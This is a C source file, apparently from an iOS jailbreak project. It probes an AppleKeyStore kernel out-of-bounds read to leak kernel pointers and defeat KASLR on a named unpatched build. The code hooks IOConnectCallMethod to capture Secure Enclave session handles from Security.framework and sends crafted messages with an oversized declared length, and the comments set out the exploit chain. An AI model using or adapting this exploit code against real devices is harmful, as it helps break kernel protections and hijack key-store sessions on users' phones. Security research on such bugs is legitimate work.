// jb_aks.c — AppleKeyStore surface probe (CVE-2026-65343, OOB read ->
// KASLR defeat). The only open media door on 23B85 is AKS (open=0 from
// the sandbox; every AGX/ANE/AVD class returned kIOReturnUnsupported).
//
// The bug lives in _LibSer_SEPControl_Deserialize: it publishes
// (payload_ptr, declared_length) without checking declared_length <=
// remaining, so declared_length=0x800 makes the driver copyout ~0x7E8
// bytes past the kernel ACM message buffer into the user output. Fixed
// in 26.6.1 (23G83), live on 26.1 (23B85).
//
// Chain:
//   1. capture a real ACM session handle by intercepting the in-process
//      IOConnectCallMethod() that Security.framework makes while signing
//      with a Secure Enclave key (DYLD_INTERPOSE, __DATA,__interpose);
//   2. replay each AKS selector with declared_length=0x800 and scan the
//      output for 0xfffffff0xxxxxxxx kernel pointers -> KASLR slide.
//
// This file is a probe (does the primitive exist here?), exactly like
// jb_ave2.c is for AVE2. It reports gate results; it never claims a
// kread/kwrite it does not have.
//
// The Secure-Enclave trigger itself lives in jb_aks_se.m (Objective-C,
// Security.framework): this file is pure C and only exposes the capture
// gates + probe. The interpose table is static data in THIS image, so
// no runtime write to any __DATA_CONST page is needed (fishhook would
// SIGBUS on 26.x).
//
// FILL: no public weaponized PoC. The zero-handle fallback sweep in the
// published PoC targets 26.6 and relies on ACM validation passing with
// an all-zero handle, which likely fails on 26.1. What is testable here
// is whether the interpose captures a real handle at all; until it
// does, a handcrafted handle stays out of scope.

#include <stdint.h>
#include <string.h>
#include <stdio.h>
#include <dlfcn.h>
#include <mach/mach.h>
#include "jb_proto.h"

/* ---- IOKit via dlsym ------------------------------------------------ */
typedef kern_return_t (*jb_ioctc_fn)(
    mach_port_t, uint32_t,
    const uint64_t *, uint32_t,
    const void *, size_t,
    uint64_t *, uint32_t *,
    void *, size_t *);

static jb_ioctc_fn g_real_ioctc;

// Interpose needs a declared symbol to take its address; we do not
// include IOKit.h (the only IOKit use here is via dlsym). This matches
// the real ABI exactly.
extern kern_return_t IOConnectCallMethod(
    mach_port_t conn, uint32_t selector,
    const uint64_t *input, uint32_t inputCnt,
    const void *inputStruct, size_t inputStructCnt,
    uint64_t *output, uint32_t *outputCnt,
    void *outputStruct, size_t *outputStructCnt);

static int aks_resolve(void)
{
    if (g_real_ioctc) return 1;
    g_real_ioctc = (jb_ioctc_fn)dlsym(RTLD_DEFAULT, "IOConnectCallMethod");
    if (!g_real_ioctc) {
        void *h = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                         RTLD_LAZY | RTLD_GLOBAL);
        if (h) g_real_ioctc = (jb_ioctc_fn)dlsym(RTLD_DEFAULT,
                                                 "IOConnectCallMethod");
    }
    return g_real_ioctc != NULL;
}

/* ---- ACM handle capture via DYLD_INTERPOSE -------------------------- */
#if !defined(DYLD_INTERPOSE)
#define DYLD_INTERPOSE(_replacement, _replacee)                          \
    __attribute__((used))                                                 \
    static struct { const void *replacement; const void *replacee; }     \
    _interpose_##_replacee                                                \
    __attribute__((section("__DATA,__interpose"))) = {                   \
        (const void *)(unsigned long)&(_replacement),                    \
        (const void *)(unsigned long)&(_replacee)                        \
    };
#endif

static volatile int          g_capture_armed;
static volatile int          g_capture_done;
static volatile uint32_t     g_cap_conn;
static uint8_t               g_cap_handle[16];

void jb_aks_arm(void)
{
    g_capture_armed = 1;
    g_capture_done = 0;
    g_cap_conn = 0;
    memset(g_cap_handle, 0, 16);
    __asm__ __volatile__("dmb ish" ::: "memory");
}

void jb_aks_disarm(void)
{
    g_capture_armed = 0;
    __asm__ __volatile__("dmb ish" ::: "memory");
}

int jb_aks_capture_done(void)
{
    return g_capture_done;
}

uint32_t jb_aks_cap_conn(void)
{
    return g_cap_conn;
}

void jb_aks_cap_handle(uint8_t out[16])
{
    memcpy(out, g_cap_handle, 16);
}

static kern_return_t jb_aks_ioctc_hook(
    mach_port_t conn, uint32_t sel,
    const uint64_t *scalin, uint32_t scalin_cnt,
    const void *structin, size_t structin_sz,
    uint64_t *scalout, uint32_t *scalout_cnt,
    void *structout, size_t *structout_sz)
{
    if (g_capture_armed && !g_capture_done && structin &&
        structin_sz >= 16) {
        const uint8_t *hdr = (const uint8_t *)structin;
        int nonzero = 0;
        for (int k = 0; k < 16; k++) if (hdr[k]) { nonzero = 1; break; }
        if (nonzero) {
            g_cap_conn = (uint32_t)conn;
            memcpy(g_cap_handle, hdr, 16);
            __asm__ __volatile__("dmb ish" ::: "memory");
            g_capture_done = 1;
        }
    }
    if (!g_real_ioctc) return KERN_FAILURE;
    return g_real_ioctc(conn, sel, scalin, scalin_cnt,
                        structin, structin_sz,
                        scalout, scalout_cnt,
                        structout, structout_sz);
}

DYLD_INTERPOSE(jb_aks_ioctc_hook, IOConnectCallMethod)

/* ---- probe ---------------------------------------------------------- */
#define AKS_OUTBUF_SZ  0x2000
#define AKS_FILL_BYTE  0xBBu
#define AKS_DECLARED   0x0800u

static int looks_like_kptr(uint64_t v)
{
    return ((v >> 32) == 0xfffffff0ULL) && (v & 0xffffffffULL) != 0;
}

static int aks_probe_selector(mach_port_t conn, const uint8_t handle[16],
                              uint32_t sel, uint64_t *slide_out)
{
    uint8_t msg[28];
    memset(msg, 0, sizeof msg);
    memcpy(msg, handle, 16);
    uint32_t decl = AKS_DECLARED;
    memcpy(msg + 24, &decl, 4);

    static uint8_t outbuf[AKS_OUTBUF_SZ];
    memset(outbuf, AKS_FILL_BYTE, AKS_OUTBUF_SZ);
    size_t outsz = AKS_OUTBUF_SZ;
    uint64_t scalo[8] = {0};
    uint32_t scaln = 8;

    kern_return_t kr = g_real_ioctc(conn, sel, NULL, 0, msg, sizeof msg,
                                    scalo, &scaln, outbuf, &outsz);

    int nonfill = 0;
    for (int i = 0; i < AKS_OUTBUF_SZ; i++)
        if (outbuf[i] != AKS_FILL_BYTE) nonfill++;

    if (nonfill == 0 && outsz == AKS_OUTBUF_SZ) return 0;

    int found = 0;
    for (size_t i = 0; i + 8 <= outsz; i += 8) {
        uint64_t v = 0;
        memcpy(&v, outbuf + i, 8);
        if (looks_like_kptr(v)) found++;
    }
    (void)kr;
    (void)slide_out;
    return found;
}

int jb_aks_probe(struct jb_aks_info *info)
{
    if (!info) return -1;
    memset(info, 0, sizeof *info);

    if (!aks_resolve()) return -2;
    info->resolve_ok = 1;

    // The SE trigger (jb_aks_se.m) arms, runs an SE key create+sign, and
    // disarms; it reports via jb_aks_capture_*. Until a real handle is
    // captured there is nothing valid to probe with: the zero-handle
    // fallback depends on ACM validation that we have no evidence for on
    // 26.1, so we report the gate result instead of spraying selectors.
    int se_ok = jb_aks_se_trigger();

    info->capture_done = jb_aks_capture_done();
    info->conn = jb_aks_cap_conn();
    if (info->capture_done) {
        uint8_t h[16];
        jb_aks_cap_handle(h);
        for (int i = 0; i < 16; i++)
            snprintf(info->handle_hex + i * 2, 3, "%02x", h[i]);
        return 0;
    }
    return se_ok ? 1 : 3;
}
